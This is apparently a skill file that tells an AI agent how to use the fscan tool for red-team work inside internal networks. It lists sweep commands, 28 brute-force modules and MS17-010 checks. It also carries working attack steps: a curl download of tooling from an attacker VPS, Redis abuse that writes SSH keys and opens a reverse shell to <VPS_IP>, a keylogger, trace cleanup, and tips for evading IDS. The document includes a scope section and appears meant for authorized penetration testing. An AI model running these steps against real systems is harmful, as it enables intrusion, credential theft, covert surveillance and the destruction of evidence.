---
name: fscan-intranet
description: "fscan v2.2.1 comprehensive intranet scanner: host discovery, port/service identification, 28 weak-credential brute-force modules, unauthorized access and high-risk vuln checks (MS17-010/SMBGhost), Redis checks, and SOCKS5 tunneling"
whenToUse: After entering an internal network (jump host/WebShell/socks5 tunnel) to quickly expand the asset surface and locate weak credentials or unauthorized access
role: internal
enabled: true
---

# fscan (Intranet Comprehensive Scanning, Weak Credentials & Vulnerabilities)

`fscan` = **breadth-first intranet sweep**: give it a C-block and within minutes it returns live hosts, open ports, service fingerprints, web titles, weak credentials, unauthorized access, and high-risk vulnerabilities. Because it is **noisy**, use it only on internal networks (use external scanning skills for internet targets).

## Division of Labor with gogo

| | fscan | gogo |
| --- | --- | --- |
| Positioning | Comprehensive sweep + brute-force + PoC checks | High-performance mapping + fingerprinting + data extraction |
| Noise | High (default 600 threads + brute-force + PoCs) | Controllable (`--opsec`, tunable threads/timeouts) |
| Use first when | Target is scoped and you need rapid weak-credential and vulnerability checks | Mapping large subnets first and collecting fingerprints/titles |

**Recommended order**: map the subnet with `gogo` first to build the asset list -> run `fscan` on confirmed live hosts for targeted credential and vulnerability checks.

## Binaries

```
Local : $DSH_HOME/redteam/toolkit/fscan/fscan          (v2.2.1, bundled in local plugin)
        $DSH_HOME/redteam/toolkit/fscan/fscan_windows_x64.exe
        $DSH_HOME/redteam/toolkit/fscan/fscan_linux_arm64
VPS   : http://<VPS_IP>:9100/fscan                     (payload directory from skill vps-reverse-shell)
```

The install script downloads only linux/amd64 `fscan`. Windows and ARM binaries must be populated manually; only the main binary above is used on the current platform.

**Transfer to jump host / target** (intranet scans must run from a host with internal reachability):

```bash
# Download directly on the jump host (payload server on VPS: ~/.dsh/redteam/toolkit/vps/vps.sh serve 9100)
curl -o fscan http://<VPS_IP>:9100/fscan && chmod +x fscan
# Or upload from local over an existing shell
```

## Discipline (Read First)

1. **Scope**: scan only authorized subnets; explicitly exclude corporate office networks, printers, ICS/OT, and cloud metadata (`169.254.169.254`) with `-eh/-ehf`.
2. **Do not crash devices**: the default `-t 600` is risky against legacy or ICS equipment. Start at `-t 100 -time 3` internally and scale up only after confirming stability.
3. **No brute-force first, then targeted**: run pass 1 with `-nobr -nopoc` to map assets; unlock brute-force/PoCs in pass 2 only after verifying asset priority and authorization.
4. **Avoid honeypots / IDS**: throttle with `-rate` and cap volume with `-maxpkts`; defenders may be monitoring.
5. **DNSLog callbacks**: `-dns -domain <DNSLOG_DOMAIN>`; never send sensitive data to public DNSLog services.

## Standard Operating Procedure (SOP)

```bash
# 0) Check local interfaces and routing table
ip a; ip route

# 1) Live host discovery (fastest way to filter reachable targets)
./fscan -h 10.0.0.0/24 -m icmp -o alive.txt -nocolor

# 2) Asset surface sweep (quietest mode: no credential checks, no PoCs)
./fscan -h 10.0.0.0/24 -np -nobr -nopoc -t 100 -time 3 -o assets.txt

# 3) Web-first pass: feed discovered HTTP ports to fingerprinting/screenshots
./fscan -h 10.0.0.0/24 -p 80,443,8080,8000,8888,9000,7001,9090 -nobr -nopoc -nocolor

# 4) Targeted credential audit (after scope verification)
./fscan -h 10.0.0.5 -m ssh -user root -pwdf /tmp/pass.txt -t 5

# 5) High-risk vulnerability and unauthenticated service checks
./fscan -h 10.0.0.0/24 -m ms17010,smbghost -nobr
./fscan -h 10.0.0.0/24 -p 6379,27017,9200,11211,2181 -nobr -nopoc
```

## Flag Reference (verified v2.2.1 `-help`)

**Targets**
```
-h  <IP|CIDR|file|domain> Target (accepts CIDR list files too)
-hf <file>                Host file        -eh/-ehf  Exclude host / exclude file
-u  <URL>  -uf <file>     Single URL / URL file     -domain <domain>
```

**Ports & Discovery**
```
-p  21,22,80,443,3306,6379,10000-10100    Ports (~150 common ports built-in)
-pf <file>  Port file        -ep Exclude ports
-np         Skip ping (port scan only, faster)      -ao  Alive check only
-nsp        Skip subnet pre-filter (faster on large CIDRs)   -ntp Skip TCP fallback probe
```

**Modes**
```
-m all        Default full pipeline (includes brute-force + PoCs)
-m icmp       Alive check only
-m <plugin>   Run specific service plugin (e.g. -m ssh / -m redis / -m smb2 / -m ms17010 / -m netbios)
-nobr         Disable brute-force   -nopoc Disable PoCs   -noredis Disable Redis write checks
```

**Concurrency & Throttling** (OPSEC essentials)
```
-t 600       Port scan threads        -time 3   Port timeout (s)
-mt 20       Module threads           -wt 5     Web timeout (s)
-gt 0        Global timeout (s)       -retry 3  Retry count
-rate 0      Max packets/min (0=unlimited)   -maxpkts 0  Total packet cap
-num 20      PoC concurrency          -icmp-rate 0.1  ICMP rate
```

**Credentials**
```
-user/-pwd      Single user/password          -userf/-pwdf  Wordlist files
-upf            user:pass pair file           -usera/-pwda  Additional entries (comma/space separated)
-hash/-hashf    NTLM hash check               -sshkey       Private key auth
```

**Exploitation (use immediately once obtained; watch the authorization boundary)**
```
-rf <pubkey>        Write a public key to Redis (writes authorized_keys to gain SSH)
-rs                Redis Shell        -rwc/-rwf/-rwp  Redis content/file/path writes
-rsh <ip:port>     Reverse shell to the given address (combine with skill vps-reverse-shell)
-sc <shellcode>    MS17-010 ShellCode
-local <plugin>    Local plugins: systeminfo / keylogger / cleaner, etc. (run on the jump host)
-start-socks5 1080 Start a SOCKS5 service on the jump host, exposing the intranet locally
-fsh-port 4444     Forward shell service port
```

**Proxy (primary usage after establishing a tunnel)**
```
-socks5 127.0.0.1:1080                 Via SOCKS5 (works with suo5 / ssh -D / frp)
-socks5 socks5://user:pass@127.0.0.1:1080
-proxy http://127.0.0.1:8080           Via HTTP proxy
```

**Output**
```
-o result.txt    Output file        -f txt|json|csv   Format
-no              Do not save file   -silent  Quiet    -nocolor/-nopg  Disable color/progress
-lang zh|en      Language           -log "base,info,success"   Log level
-dns             DNS logging (with -domain for OOB detection)
-perf            Emit performance stats JSON
```

## Core Scenarios

### 1. Scanning Through a Tunnel (Most Common)

```bash
# Prerequisite: active socks5 tunnel (skill suo5-tunnel or ssh -D)
# Verified: fscan -socks5 routes traffic through the tunnel
./fscan -h 10.0.0.0/24 -p 22,80,445,3306,6379 -np -nobr -nopoc \
        -socks5 127.0.0.1:1080 -t 50 -time 5 -o intranet.txt
```

Note: avoid excessive threads through a proxy (the tunnel itself is the bottleneck); `-t 50` is sufficient.

### 2. Exposing a Tunnel from a Jump Host

Run on the jump host to expose internal subnets through the VPS and forward locally over SSH:

```bash
./fscan -start-socks5 1080      # Jump host :1080 acts as SOCKS5
# Reverse tunnel to VPS: ssh -R 9200:127.0.0.1:1080 ubuntu@<VPS_IP>
# Local forward: ssh -L 1080:127.0.0.1:9200 ubuntu@<VPS_IP>
# Then point all tools to -socks5 127.0.0.1:1080
```

### 3. Direct Access via Redis

```bash
./fscan -h 10.0.0.5 -p 6379 -m redis -rf ~/.ssh/id_rsa.pub     # Write public key → SSH in
./fscan -h 10.0.0.5 -p 6379 -rs                                  # Redis Shell
./fscan -h 10.0.0.5 -p 6379 -rsh <VPS_IP>:9000                   # Reverse to the VPS listener
```

### 4. After Landing on the Server

```bash
./fscan -local systeminfo        # System info, environment variables, domain controllers, network interfaces
./fscan -local keylogger         # Keylogger (specify output with -keylog-output)
./fscan -local cleaner           # Clean up traces
```

## Store Recording (Mandatory)

Parse fscan's sectioned text output and record items individually:

```bash
# Per live host
redteam_asset_add  { engagement, ip, source: "fscan", tags: ["internal"] }
# Per open port/service
redteam_asset_add  { engagement, ip, port, service, banner }   # or link via asset_link
# Verified credentials and access
redteam_credential_add { engagement, host, username, secret_type, secret_ref: "runs/fscan-<cidr>.txt" }
redteam_access_add     { engagement, host, username, method: "ssh", privilege, session_ref }
# Confirmed vulnerabilities (attach http_evidence or equivalent proof)
redteam_vuln_add   { engagement, target, name: "Redis unauthenticated access", severity: "high", evidence_ref }
```

**Rule**: keep the `-o` output file in `runs/` as evidence rather than only viewing terminal output.

## Troubleshooting

| Symptom | Fix |
| --- | --- |
| Scan stalls or runs very slowly | Drop `-np`, lower `-t`, raise `-time`; on large CIDRs run `-m icmp` first to filter live hosts |
| All ports report open (false positives) | Inline firewall/LB returns SYN-ACK; raise `-time` and re-check with `-retry` |
| ICMP fails | Requires root / `CAP_NET_RAW`; use `sudo ./fscan -m icmp` or scan ports directly with `-np` |
| Account lockouts during credential checks | Test a small batch with `-usera` first to verify lockout policy (especially on domain accounts) |
| Garbled output | Use `-lang en` or `export LANG=en_US.UTF-8` |
| Quieter profile | `-nobr -nopoc -nocolor -nopg -t 50 -rate 6000`, plus `-silent` if needed |

## Related Skills

- `gogo-intranet`: map the subnet surface first
- `suo5-tunnel`: HTTP-to-SOCKS5 tunnel supplying `-socks5` for fscan
- `vps-reverse-shell`: relay host and artifact delivery
- `webshell-toolkit`: endpoint client management
